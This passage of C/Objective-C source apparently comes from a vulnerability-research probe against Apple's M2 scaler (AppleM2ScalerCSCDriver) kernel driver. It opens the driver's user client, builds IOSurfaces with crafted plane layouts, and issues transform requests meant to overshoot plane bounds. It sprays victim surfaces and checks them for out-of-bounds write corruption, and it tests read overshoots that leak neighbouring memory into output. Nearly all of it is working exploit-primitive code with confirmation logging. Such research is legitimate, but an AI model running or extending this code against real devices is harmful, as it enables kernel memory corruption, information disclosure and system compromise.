        @"IOSurfacePixelFormat": @(0x34323066),
        @"IOSurfacePlaneInfo": @[ p0, p1, p2, p3 ] });
}

static IOSurfaceRef make_420f_dst_noabsorb(uint32_t w) {
    // Two-plane destination: chroma (p1) is the last plane, so the stride
    // overshoot leaves the IOSurface allocation and lands in the next DART page.
    uint32_t h = 4096;
    size_t p0sz = (size_t)w * h;
    size_t p1sz = (size_t)(w / 2) * 2048;
    NSDictionary *p0 = @{ @"IOSurfacePlaneWidth": @(w), @"IOSurfacePlaneHeight": @(h),
                          @"IOSurfacePlaneBytesPerRow": @(w), @"IOSurfacePlaneOffset": @0,
                          @"IOSurfacePlaneSize": @(p0sz) };
    NSDictionary *p1 = @{ @"IOSurfacePlaneWidth": @(w / 2), @"IOSurfacePlaneHeight": @2048,
                          @"IOSurfacePlaneBytesPerRow": @(w / 2), @"IOSurfacePlaneOffset": @(p0sz),
                          @"IOSurfacePlaneSize": @(p1sz) };
    return gIOSurfaceCreate((__bridge CFDictionaryRef)@{
        @"IOSurfaceWidth": @(w), @"IOSurfaceHeight": @(h),
        @"IOSurfacePixelFormat": @(0x34323066),
        @"IOSurfacePlaneInfo": @[ p0, p1 ] });
}

static void build_transform_request(uint8_t *q, uint32_t srcID, uint32_t dstID,
                                    int32_t w, int32_t h, int32_t y) {
    memset(q, 0, 0x1b0);
    *(uint32_t *)(q + 0x00) = srcID;
    *(uint32_t *)(q + 0x04) = dstID;
    *(uint64_t *)(q + 0x20) = 0x3000;
    *(int32_t *)(q + 0x48) = w;
    *(int32_t *)(q + 0x4c) = h;
    *(int32_t *)(q + 0x70) = w;
    *(int32_t *)(q + 0x74) = h;
    int32_t *r = (int32_t *)(q + 0x60);
    r[0] = 0; r[1] = y; r[2] = w; r[3] = h;
}

static int run_direct_probe(void) {
    if (!load_iosurface()) return -1;
    if (!gIOSurfaceGetID || !gIOSurfaceGetAllocSize || !gIOSurfaceGetBaseAddressOfPlane) {
        log_both("direct: missing IOSurface plane symbols");
        return -1;
    }

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                                                   IOServiceMatching("AppleM2ScalerCSCDriver"));
    log_both("direct: service=0x%x", svc);
    if (!svc) return -1;

    io_connect_t conn = 0;
    for (uint32_t t = 0; t <= 3 && !conn; t++) {
        io_connect_t c = 0;
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), t, &c);
        log_both("direct: IOServiceOpen type=%u kr=0x%x conn=0x%x", t, kr, c);
        if (kr == KERN_SUCCESS && c) conn = c;
    }
    if (!conn) {
        log_both("direct: could not open user client");
        IOObjectRelease(svc);
        return -1;
    }

    struct { uint64_t a, b, c; } in0 = { 2, 0xc350, 0x7a120 };
    kern_return_t kc = IOConnectCallStructMethod(conn, 0xa, &in0, sizeof(in0), NULL, NULL);
    log_both("direct: session sel=0xa kr=0x%x", kc);
    if (kc != KERN_SUCCESS) {
        IOServiceClose(conn);
        IOObjectRelease(svc);
        return -1;
    }

    const uint32_t widths[] = { 1024, 4096 };
    for (size_t wi = 0; wi < sizeof(widths)/sizeof(widths[0]); wi++) {
        uint32_t w = widths[wi];
        IOSurfaceRef src = make_420f_src(w);
        IOSurfaceRef dst = make_420f_dst(w);
        if (!src || !dst) {
            log_both("direct: create fail w=%u src=%p dst=%p", w, src, dst);
            if (src) CFRelease(src);
            if (dst) CFRelease(dst);
            continue;
        }

        uint8_t *s0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 0);
        uint8_t *s1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 1);
        uint8_t *s2 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 2);
        uint8_t *d0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 0);
        uint8_t *d1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 1);
        uint8_t *d2 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 2);
        size_t p0sz = (size_t)w * 16;
        size_t p1sz = (size_t)(w / 2) * 8;
        size_t p2sz = (size_t)w * 2;
        size_t dp0sz = (size_t)w * 4096;
        size_t dp1sz = (size_t)(w / 2) * 2048;
        size_t dp2sz = (size_t)w * 1024;

        gIOSurfaceLock(src, 0, NULL);
        if (s0) { memset(s0, 0x5A, p0sz); for (size_t r = 0; r * w < p0sz; r++) s0[r * w] = (uint8_t)(0xA0 + (r & 0x0f)); }
        if (s1) memset(s1, 0x5A, p1sz);
        if (s2) memset(s2, 0x5A, p2sz);
        gIOSurfaceUnlock(src, 0, NULL);

        gIOSurfaceLock(dst, 0, NULL);
        if (d0) memset(d0, 0xCC, dp0sz);
        if (d1) memset(d1, 0xCC, dp1sz);
        if (d2) memset(d2, 0xCC, dp2sz);
        gIOSurfaceUnlock(dst, 0, NULL);

        uint32_t sid = gIOSurfaceGetID(src);
        uint32_t did = gIOSurfaceGetID(dst);
        uint8_t q[0x1b0];
        uint32_t cmd = 0;

        // Safe: request at the top of the plane.
        build_transform_request(q, sid, did, (int32_t)w, 16, 0);
        mark_case("direct", "safe y=0", (int64_t)w, 0, 0, 0);
        kern_return_t kr = IOConnectCallStructMethod(conn, 1, q, sizeof(q), NULL, NULL);
        log_case("direct", "safe y=0", (int64_t)w, 0, 0, 0, kr, cmd);

        // OOB: last row group; chroma overshoot lands in plane 2 head.
        build_transform_request(q, sid, did, (int32_t)w, 16, 4080);
        mark_case("direct", "oob y=4080", (int64_t)w, 0, 0, 0);
        kr = IOConnectCallStructMethod(conn, 1, q, sizeof(q), NULL, NULL);
        log_case("direct", "oob y=4080", (int64_t)w, 0, 0, 0, kr, cmd);

        if (kr == KERN_SUCCESS && d2) {
            gIOSurfaceLock(dst, 0, NULL);
            size_t dirty = 0; long first = -1, last = -1;
            for (size_t k = 0; k < 4096 && k < dp2sz; k++) {
                if (d2[k] != 0xCC) {
                    if (first < 0) first = (long)k;
                    last = (long)k;
                    dirty++;
                }
            }
            gIOSurfaceUnlock(dst, 0, NULL);
            log_both("direct: w=%u oob p2 dirty=%zu first=%ld last=%ld", w, dirty, first, last);
            if (dirty > 0) {
                log_both("direct: SILENT OOB WRITE CONFIRMED w=%u", w);
            }
        }

        CFRelease(src);
        CFRelease(dst);
    }

    IOServiceClose(conn);
    IOObjectRelease(svc);
    return 0;
}

#define VICTIM_COUNT 8

static io_connect_t open_scaler_session(io_service_t *svcOut) {
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                                                   IOServiceMatching("AppleM2ScalerCSCDriver"));
    log_both("directx: service=0x%x", svc);
    if (!svc) return 0;

    io_connect_t conn = 0;
    for (uint32_t t = 0; t <= 3 && !conn; t++) {
        io_connect_t c = 0;
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), t, &c);
        log_both("directx: IOServiceOpen type=%u kr=0x%x conn=0x%x", t, kr, c);
        if (kr == KERN_SUCCESS && c) conn = c;
    }
    if (!conn) {
        IOObjectRelease(svc);
        return 0;
    }

    struct { uint64_t a, b, c; } in0 = { 2, 0xc350, 0x7a120 };
    kern_return_t kc = IOConnectCallStructMethod(conn, 0xa, &in0, sizeof(in0), NULL, NULL);
    log_both("directx: session sel=0xa kr=0x%x", kc);
    if (kc != KERN_SUCCESS) {
        IOServiceClose(conn);
        IOObjectRelease(svc);
        return 0;
    }
    *svcOut = svc;
    return conn;
}

static int run_direct_cross(void) {
    if (!load_iosurface()) return -1;
    if (!gIOSurfaceGetID || !gIOSurfaceGetAllocSize || !gIOSurfaceGetBaseAddressOfPlane) {
        log_both("directx: missing IOSurface plane symbols");
        return -1;
    }

    io_service_t svc = 0;
    io_connect_t conn = open_scaler_session(&svc);
    if (!conn) return -1;

    const uint32_t widths[] = { 1024, 4096 };
    for (size_t wi = 0; wi < sizeof(widths)/sizeof(widths[0]); wi++) {
        uint32_t w = widths[wi];
        IOSurfaceRef src = make_420f_src(w);
        IOSurfaceRef dst = make_420f_dst_noabsorb(w);
        if (!src || !dst) {
            log_both("directx: create fail w=%u src=%p dst=%p", w, src, dst);
            if (src) CFRelease(src);
            if (dst) CFRelease(dst);
            continue;
        }

        IOSurfaceRef victims[VICTIM_COUNT];
        memset(victims, 0, sizeof(victims));
        for (int i = 0; i < VICTIM_COUNT; i++) {
            victims[i] = make_surface(64, 64, 'BGRA', 0x4000, nil, nil);
            if (victims[i]) fill_surface_pattern(victims[i], 0xEE, 0x4000);
        }

        uint8_t *s0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 0);
        uint8_t *s1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 1);
        uint8_t *s2 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 2);
        uint8_t *d0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 0);
        uint8_t *d1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 1);
        size_t p0sz = (size_t)w * 16;
        size_t p1sz = (size_t)(w / 2) * 8;
        size_t p2sz = (size_t)w * 2;
        size_t dp0sz = (size_t)w * 4096;
        size_t dp1sz = (size_t)(w / 2) * 2048;

        gIOSurfaceLock(src, 0, NULL);
        if (s0) { memset(s0, 0x5A, p0sz); for (size_t r = 0; r * w < p0sz; r++) s0[r * w] = (uint8_t)(0xA0 + (r & 0x0f)); }
        if (s1) memset(s1, 0x5A, p1sz);
        if (s2) memset(s2, 0x5A, p2sz);
        gIOSurfaceUnlock(src, 0, NULL);

        gIOSurfaceLock(dst, 0, NULL);
        if (d0) memset(d0, 0xCC, dp0sz);
        if (d1) memset(d1, 0xCC, dp1sz);
        gIOSurfaceUnlock(dst, 0, NULL);

        uint32_t sid = gIOSurfaceGetID(src);
        uint32_t did = gIOSurfaceGetID(dst);
        uint8_t q[0x1b0];
        uint32_t cmd = 0;

        build_transform_request(q, sid, did, (int32_t)w, 16, 0);
        mark_case("directx", "safe y=0", (int64_t)w, 0, 0, 0);
        kern_return_t kr = IOConnectCallStructMethod(conn, 1, q, sizeof(q), NULL, NULL);
        log_case("directx", "safe y=0", (int64_t)w, 0, 0, 0, kr, cmd);

        build_transform_request(q, sid, did, (int32_t)w, 16, 4080);
        mark_case("directx", "oob y=4080", (int64_t)w, 0, 0, 0);
        kr = IOConnectCallStructMethod(conn, 1, q, sizeof(q), NULL, NULL);
        log_case("directx", "oob y=4080", (int64_t)w, 0, 0, 0, kr, cmd);

        int total_dirty = 0;
        if (kr == KERN_SUCCESS) {
            for (int i = 0; i < VICTIM_COUNT; i++) {
                if (!victims[i]) continue;
                size_t first = 0;
                int changed = scan_surface_pattern(victims[i], 0xEE, 0x4000, &first);
                log_both("directx: w=%u victim %d dirty=%d first=0x%zx", w, i, changed, first);
                total_dirty += changed;
            }
        }
        log_both("directx: w=%u total victim dirty=%d", w, total_dirty);
        if (total_dirty > 0) {
            log_both("directx: CROSS-SURFACE OOB WRITE CONFIRMED w=%u", w);
        }

        for (int i = 0; i < VICTIM_COUNT; i++) if (victims[i]) CFRelease(victims[i]);
        CFRelease(src);
        CFRelease(dst);
    }

    IOServiceClose(conn);
    IOObjectRelease(svc);
    return 0;
}

static int run_read_matrix(void) {
    if (!load_iosurface()) return -1;
    if (!gIOSurfaceGetID || !gIOSurfaceGetBaseAddressOfPlane) {
        log_both("readmatrix: missing IOSurface plane symbols");
        return -1;
    }

    io_service_t svc = 0;
    io_connect_t conn = open_scaler_session(&svc);
    if (!conn) return -1;

    const uint32_t widths[] = { 1024, 4096 };
    const uint32_t marker = 0xDEADBEEFu;

    // Case A: source has an absorbing p2. The read overshoot from chroma p1
    // should pull p2 bytes and the driver should copy them to destination.
    for (size_t wi = 0; wi < sizeof(widths)/sizeof(widths[0]); wi++) {
        uint32_t w = widths[wi];
        IOSurfaceRef src = make_420f_src(w);
        IOSurfaceRef dst = make_420f_dst(w);
        if (!src || !dst) {
            log_both("readmatrix: A create fail w=%u", w);
            if (src) CFRelease(src);
            if (dst) CFRelease(dst);
            continue;
        }
        uint8_t *s0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 0);
        uint8_t *s1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 1);
        uint8_t *s2 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 2);
        uint8_t *d0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 0);
        uint8_t *d1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 1);
        size_t p0sz = (size_t)w * 16, p1sz = (size_t)(w / 2) * 8, p2sz = (size_t)w * 2;
        size_t dp0sz = (size_t)w * 4096, dp1sz = (size_t)(w / 2) * 2048;

        gIOSurfaceLock(src, 0, NULL);
        if (s0) memset(s0, 0x5A, p0sz);
        if (s1) memset(s1, 0x5A, p1sz);
        if (s2) for (size_t i = 0; i + 4 <= p2sz; i += 4) memcpy(s2 + i, &marker, 4);
        gIOSurfaceUnlock(src, 0, NULL);
        gIOSurfaceLock(dst, 0, NULL);
        if (d0) memset(d0, 0xCC, dp0sz);
        if (d1) memset(d1, 0xCC, dp1sz);
        gIOSurfaceUnlock(dst, 0, NULL);

        uint8_t q[0x1b0];
        uint32_t cmd = 0;
        build_transform_request(q, gIOSurfaceGetID(src), gIOSurfaceGetID(dst), (int32_t)w, 16, 4080);
        mark_case("readA", "src-p2-absorb", (int64_t)w, 0, 0, 0);
        kern_return_t kr = IOConnectCallStructMethod(conn, 1, q, sizeof(q), NULL, NULL);
        log_case("readA", "src-p2-absorb", (int64_t)w, 0, 0, 0, kr, cmd);

        if (kr == KERN_SUCCESS && d1) {
            gIOSurfaceLock(dst, 0, NULL);
            size_t hits = count_u32_pattern(d1, dp1sz, marker);
            gIOSurfaceUnlock(dst, 0, NULL);
            log_both("readmatrix: A w=%u marker_hits_dst_p1=%zu", w, hits);
            if (hits > 0) log_both("readmatrix: READ OVERSHOOT CONFIRMED (source p2 -> destination) w=%u", w);
        }
        CFRelease(src);
        CFRelease(dst);
    }

    // Case B: source has no absorbing p2. If the page after source p1 is
    // mapped, the read overshoot leaks it into the destination.
    for (size_t wi = 0; wi < sizeof(widths)/sizeof(widths[0]); wi++) {
        uint32_t w = widths[wi];
        IOSurfaceRef src = make_420f_src_noabsorb(w);
        IOSurfaceRef dst = make_420f_dst(w);
        if (!src || !dst) {
            log_both("readmatrix: B create fail w=%u", w);
            if (src) CFRelease(src);
            if (dst) CFRelease(dst);
            continue;
        }
        uint8_t *s0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 0);
        uint8_t *s1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 1);
        uint8_t *d1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 1);
        size_t p0sz = (size_t)w * 16, p1sz = (size_t)(w / 2) * 8;
        size_t dp1sz = (size_t)(w / 2) * 2048;

        gIOSurfaceLock(src, 0, NULL);
        if (s0) memset(s0, 0x5A, p0sz);
        if (s1) memset(s1, 0x5A, p1sz);
        gIOSurfaceUnlock(src, 0, NULL);
        gIOSurfaceLock(dst, 0, NULL);
        if (d1) memset(d1, 0xCC, dp1sz);
        gIOSurfaceUnlock(dst, 0, NULL);

        uint8_t q[0x1b0];
        uint32_t cmd = 0;
        build_transform_request(q, gIOSurfaceGetID(src), gIOSurfaceGetID(dst), (int32_t)w, 16, 4080);
        mark_case("readB", "src-noabsorb", (int64_t)w, 0, 0, 0);
        kern_return_t kr = IOConnectCallStructMethod(conn, 1, q, sizeof(q), NULL, NULL);
        log_case("readB", "src-noabsorb", (int64_t)w, 0, 0, 0, kr, cmd);

        if (kr == KERN_SUCCESS && d1) {
            gIOSurfaceLock(dst, 0, NULL);
            size_t odd = 0; long first = -1;
            for (size_t i = 0; i < dp1sz; i++) {
                if (d1[i] != 0x5A && d1[i] != 0xCC) {
                    if (first < 0) first = (long)i;
                    odd++;
                }
            }
            log_both("readmatrix: B w=%u unexpected_bytes=%zu first=%ld", w, odd, first);
            if (odd > 0) {
                NSMutableString *hex = [NSMutableString string];
                for (size_t i = (first >= 0 ? (size_t)first : 0); i < dp1sz && i < (size_t)(first + 32); i++)
                    [hex appendFormat:@"%02x ", d1[i]];
                log_both("readmatrix: B leaked head = %@", hex);
            }
            gIOSurfaceUnlock(dst, 0, NULL);
        }
        CFRelease(src);
        CFRelease(dst);
    }

    // Case C: destination has no absorb plane; source is mapped too. Check
    // whether the write overshoot lands in the source mapping.
    for (size_t wi = 0; wi < sizeof(widths)/sizeof(widths[0]); wi++) {
        uint32_t w = widths[wi];
        IOSurfaceRef src = make_420f_src(w);
        IOSurfaceRef dst = make_420f_dst_noabsorb(w);
        if (!src || !dst) {
            log_both("readmatrix: C create fail w=%u", w);
            if (src) CFRelease(src);
            if (dst) CFRelease(dst);
            continue;
        }
        uint8_t *s0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 0);
        uint8_t *s1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 1);
        uint8_t *d0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 0);
        uint8_t *d1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 1);
        size_t p0sz = (size_t)w * 16, p1sz = (size_t)(w / 2) * 8;
        size_t dp0sz = (size_t)w * 4096, dp1sz = (size_t)(w / 2) * 2048;

        gIOSurfaceLock(src, 0, NULL);
        if (s0) memset(s0, 0x5A, p0sz);
        if (s1) memset(s1, 0x5A, p1sz);
        gIOSurfaceUnlock(src, 0, NULL);
        gIOSurfaceLock(dst, 0, NULL);
        if (d0) memset(d0, 0xCC, dp0sz);
        if (d1) memset(d1, 0xCC, dp1sz);
        gIOSurfaceUnlock(dst, 0, NULL);

        uint8_t q[0x1b0];
        uint32_t cmd = 0;
        build_transform_request(q, gIOSurfaceGetID(src), gIOSurfaceGetID(dst), (int32_t)w, 16, 4080);
        mark_case("readC", "dst-noabsorb", (int64_t)w, 0, 0, 0);
        kern_return_t kr = IOConnectCallStructMethod(conn, 1, q, sizeof(q), NULL, NULL);
        log_case("readC", "dst-noabsorb", (int64_t)w, 0, 0, 0, kr, cmd);

        if (kr == KERN_SUCCESS && s0) {
            gIOSurfaceLock(src, 0, NULL);
            size_t dirty = 0; long first = -1;
            for (size_t i = 0; i < p0sz; i++) if (s0[i] != 0x5A) { if (first < 0) first = (long)i; dirty++; }
            log_both("readmatrix: C w=%u src_dirty=%zu first=%ld", w, dirty, first);
            if (dirty > 0) log_both("readmatrix: DEST->SOURCE OOB WRITE CONFIRMED w=%u", w);
            gIOSurfaceUnlock(src, 0, NULL);
        }
        CFRelease(src);
        CFRelease(dst);
    }

    IOServiceClose(conn);
    IOObjectRelease(svc);
    return 0;
}

static int run_readA_matrix(void) {
    if (!load_iosurface()) return -1;
    if (!gIOSurfaceGetID || !gIOSurfaceGetBaseAddressOfPlane) {
        log_both("readA2: missing IOSurface plane symbols");
        return -1;
    }

    io_service_t svc = 0;
    io_connect_t conn = open_scaler_session(&svc);
    if (!conn) return -1;

    const uint32_t widths[] = { 1024, 4096 };
    const uint32_t marker = 0xDEADBEEFu;
    const uint32_t p3mark = 0xCAFEBABEu;

    for (size_t wi = 0; wi < sizeof(widths)/sizeof(widths[0]); wi++) {
        uint32_t w = widths[wi];
        IOSurfaceRef src = make_420f_src(w);
        IOSurfaceRef dst = (w == 1024) ? make_420f_dst(w) : make_420f_dst4(w);
        if (!src || !dst) {
            log_both("readA2: create fail w=%u src=%p dst=%p", w, src, dst);
            if (src) CFRelease(src);
            if (dst) CFRelease(dst);
            continue;
        }
        uint8_t *s0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 0);
        uint8_t *s1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 1);
        uint8_t *s2 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 2);
        uint8_t *d0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 0);
        uint8_t *d1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 1);
        uint8_t *d3 = (w == 1024) ? NULL : (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 3);
        size_t p0sz = (size_t)w * 16, p1sz = (size_t)(w / 2) * 8, p2sz = (size_t)w * 2;
        size_t dp0sz = (size_t)w * 4096, dp1sz = (size_t)(w / 2) * 2048;
        size_t p3sz = (size_t)w * 64;

        gIOSurfaceLock(src, 0, NULL);
        if (s0) memset(s0, 0x5A, p0sz);
        if (s1) memset(s1, 0x5A, p1sz);
        if (s2) for (size_t i = 0; i + 4 <= p2sz; i += 4) memcpy(s2 + i, &marker, 4);
        gIOSurfaceUnlock(src, 0, NULL);
        gIOSurfaceLock(dst, 0, NULL);
        if (d0) memset(d0, 0xCC, dp0sz);
        if (d1) memset(d1, 0xCC, dp1sz);
        if (d3) for (size_t i = 0; i + 4 <= p3sz; i += 4) memcpy(d3 + i, &p3mark, 4);
        gIOSurfaceUnlock(dst, 0, NULL);

        uint8_t q[0x1b0];
        uint32_t cmd = 0;
        build_transform_request(q, gIOSurfaceGetID(src), gIOSurfaceGetID(dst), (int32_t)w, 16, 4080);
        mark_case("readA2", w == 1024 ? "3-plane" : "4-plane-p3", (int64_t)w, 0, 0, 0);
        kern_return_t kr = IOConnectCallStructMethod(conn, 1, q, sizeof(q), NULL, NULL);
        log_case("readA2", w == 1024 ? "3-plane" : "4-plane-p3", (int64_t)w, 0, 0, 0, kr, cmd);

        if (kr == KERN_SUCCESS && d1) {
            gIOSurfaceLock(dst, 0, NULL);
            size_t hits = count_u32_pattern(d1, dp1sz, marker);
            size_t p3changed = 0;
            if (d3) {
                for (size_t i = 0; i + 4 <= p3sz; i += 4) {
                    uint32_t v;
                    memcpy(&v, d3 + i, 4);
                    if (v != p3mark) p3changed++;
                }
            }
            gIOSurfaceUnlock(dst, 0, NULL);
            log_both("readA2: w=%u marker_hits=%zu p3_changed=%zu", w, hits, p3changed);
            if (hits > 0) log_both("readA2: READ OVERSHOOT CONFIRMED w=%u", w);
            if (p3changed > 0) log_both("readA2: P3 READ/WRITE EFFECT w=%u changed=%zu", w, p3changed);
        }
        CFRelease(src);
        CFRelease(dst);
    }

    IOServiceClose(conn);
    IOObjectRelease(svc);
    return 0;
}

static int run_metadata_matrix(void) {
    if (!load_iosurface()) return -1;
    if (!gIOSurfaceGetID || !gIOSurfaceGetBaseAddressOfPlane) {
        log_both("meta: missing IOSurface plane symbols");
        return -1;
    }

    io_service_t svc = 0;
    io_connect_t conn = open_scaler_session(&svc);
    if (!conn) return -1;

    uint32_t w = 4096;
    uint32_t marker = 0xCAFEBABEu;

    // Stage A: use the 4-plane surface as a source. If the metadata/p3 data
    // is copied into destination output, B will contain the p3 marker.
    {
        IOSurfaceRef A = make_420f_dst4(w);
        IOSurfaceRef B = make_420f_dst(w);
        if (!A || !B) {
            log_both("meta: A/B create fail A=%p B=%p", A, B);
            if (A) CFRelease(A);
            if (B) CFRelease(B);
        } else {
            uint8_t *a0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(A, 0);
            uint8_t *a1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(A, 1);
            uint8_t *a2 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(A, 2);
            uint8_t *a3 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(A, 3);
            uint8_t *b0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(B, 0);
            uint8_t *b1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(B, 1);
            size_t ap0 = (size_t)w * 4096, ap1 = (size_t)(w / 2) * 2048, ap2 = (size_t)w * 1024;
            size_t ap3 = (size_t)w * 64;
            size_t bp0 = (size_t)w * 4096, bp1 = (size_t)(w / 2) * 2048;

            gIOSurfaceLock(A, 0, NULL);
            if (a0) memset(a0, 0x5A, ap0);
            if (a1) memset(a1, 0x5A, ap1);
            if (a2) memset(a2, 0x5A, ap2);
            if (a3) for (size_t i = 0; i + 4 <= ap3; i += 4) memcpy(a3 + i, &marker, 4);
            gIOSurfaceUnlock(A, 0, NULL);
            gIOSurfaceLock(B, 0, NULL);
            if (b0) memset(b0, 0xCC, bp0);
            if (b1) memset(b1, 0xCC, bp1);
            gIOSurfaceUnlock(B, 0, NULL);

            uint8_t q[0x1b0];
            uint32_t cmd = 0;
            build_transform_request(q, gIOSurfaceGetID(A), gIOSurfaceGetID(B), (int32_t)w, 16, 0);
            mark_case("metaA", "4plane-src y=0", (int64_t)w, 0, 0, 0);
            kern_return_t kr = IOConnectCallStructMethod(conn, 1, q, sizeof(q), NULL, NULL);
            log_case("metaA", "4plane-src y=0", (int64_t)w, 0, 0, 0, kr, cmd);

            build_transform_request(q, gIOSurfaceGetID(A), gIOSurfaceGetID(B), (int32_t)w, 16, 4080);
            mark_case("metaA", "4plane-src y=4080", (int64_t)w, 0, 0, 0);
            kr = IOConnectCallStructMethod(conn, 1, q, sizeof(q), NULL, NULL);
            log_case("metaA", "4plane-src y=4080", (int64_t)w, 0, 0, 0, kr, cmd);

            if (kr == KERN_SUCCESS && b1) {
                gIOSurfaceLock(B, 0, NULL);
                size_t hits = count_u32_pattern(b1, bp1, marker);
                gIOSurfaceUnlock(B, 0, NULL);
                log_both("meta: A->B p3 marker hits in B p1 = %zu", hits);
                if (hits > 0) log_both("meta: METADATA/P3 DATA LEAKED INTO DESTINATION");
            }
            CFRelease(A);
            CFRelease(B);
        }
    }

    // Stage B: fill p3 (the read target) with controlled patterns and see if
    // the driver treats it as tile/metadata and changes behavior.
    {
        const uint32_t patterns[] = { 0x00000000u, 0xFFFFFFFFu, 0xCAFEBABEu, 0x01020304u };
        for (size_t pi = 0; pi < sizeof(patterns)/sizeof(patterns[0]); pi++) {
            IOSurfaceRef src = make_420f_src(w);
            IOSurfaceRef dst = make_420f_dst4(w);
            if (!src || !dst) {
                log_both("meta: B%zu create fail", pi);
                if (src) CFRelease(src);
                if (dst) CFRelease(dst);
                continue;
            }
            uint8_t *s0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 0);
            uint8_t *s1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(src, 1);
            uint8_t *d0 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 0);
            uint8_t *d1 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 1);
            uint8_t *d3 = (uint8_t *)gIOSurfaceGetBaseAddressOfPlane(dst, 3);
            size_t sp0 = (size_t)w * 16, sp1 = (size_t)(w / 2) * 8;
            size_t dp0 = (size_t)w * 4096, dp1 = (size_t)(w / 2) * 2048, dp3 = (size_t)w * 64;

            gIOSurfaceLock(src, 0, NULL);
            if (s0) memset(s0, 0x5A, sp0);
            if (s1) memset(s1, 0x5A, sp1);
            gIOSurfaceUnlock(src, 0, NULL);
            gIOSurfaceLock(dst, 0, NULL);
            if (d0) memset(d0, 0xCC, dp0);
            if (d1) memset(d1, 0xCC, dp1);
            if (d3) {
                for (size_t i = 0; i + 4 <= dp3; i += 4) {
                    uint32_t v = (pi == 3) ? (uint32_t)(0x10000000u + i) : patterns[pi];
                    memcpy(d3 + i, &v, 4);
                }
            }
            gIOSurfaceUnlock(dst, 0, NULL);

            uint8_t q[0x1b0];
            uint32_t cmd = 0;
            char layout[48];
            snprintf(layout, sizeof(layout), "p3 pattern %zu", pi);
            build_transform_request(q, gIOSurfaceGetID(src), gIOSurfaceGetID(dst), (int32_t)w, 16, 4080);
            mark_case("metaB", layout, (int64_t)patterns[pi], 0, 0, 0);
            kern_return_t kr = IOConnectCallStructMethod(conn, 1, q, sizeof(q), NULL, NULL);
            log_case("metaB", layout, (int64_t)patterns[pi], 0, 0, 0, kr, cmd);

            if (kr == KERN_SUCCESS) {
                gIOSurfaceLock(dst, 0, NULL);
                size_t changed = 0;
                if (d3) {
                    for (size_t i = 0; i + 4 <= dp3; i += 4) {
                        uint32_t v;
                        memcpy(&v, d3 + i, 4);
                        uint32_t expect = (pi == 3) ? (uint32_t)(0x10000000u + i) : patterns[pi];
                        if (v != expect) changed++;
                    }
                }
                // Scan the user-visible output planes for the p3 pattern.
                uint32_t probe = (pi == 3) ? 0x10000000u : patterns[pi];
                size_t hits0 = d0 ? count_u32_pattern(d0, dp0, probe) : 0;
                size_t hits1 = d1 ? count_u32_pattern(d1, dp1, probe) : 0;
                gIOSurfaceUnlock(dst, 0, NULL);
                log_both("meta: p3 pattern %zu changed_words=%zu out_hits p0=%zu p1=%zu",
                         pi, changed, hits0, hits1);
                if (changed > 0) log_both("meta: P3 METADATA PARSED/MODIFIED pattern=%zu", pi);
                if (hits0 > 0 || hits1 > 0) log_both("meta: P3 DATA LEAKED INTO DESTINATION OUTPUT pattern=%zu", pi);
            }
            CFRelease(src);
            CFRelease(dst);
        }
    }

    IOServiceClose(conn);
    IOObjectRelease(svc);
    return 0;
}

int run_scaler_probe(int full) {
    if (full == 5) return run_direct_probe();
    if (full == 6) return run_direct_cross();
    if (full == 7) return run_read_matrix();
    if (full == 8) return run_readA_matrix();
    if (full == 9) return run_metadata_matrix();

    BOOL ios_ok = load_iosurface();
    BOOL acc_ok = load_accelerator();
    if (!ios_ok || !acc_ok) {
        log_both("init fail iosurface=%d accelerator=%d", ios_ok, acc_ok);
        return -1;
    }

    IOSurfaceAcceleratorRef acc = NULL;
    IOReturn kr = gCreate(kCFAllocatorDefault, NULL, &acc);
    if (kr != kIOReturnSuccess || !acc) {
        log_both("accelerator create fail kr=0x%x acc=%p", kr, acc);
        return -1;
    }

    // Normal BGRA source/destination for the crop-rectangle vector.
    IOSurfaceRef src = make_surface(64, 64, 'BGRA', 64 * 64 * 4, nil, nil);
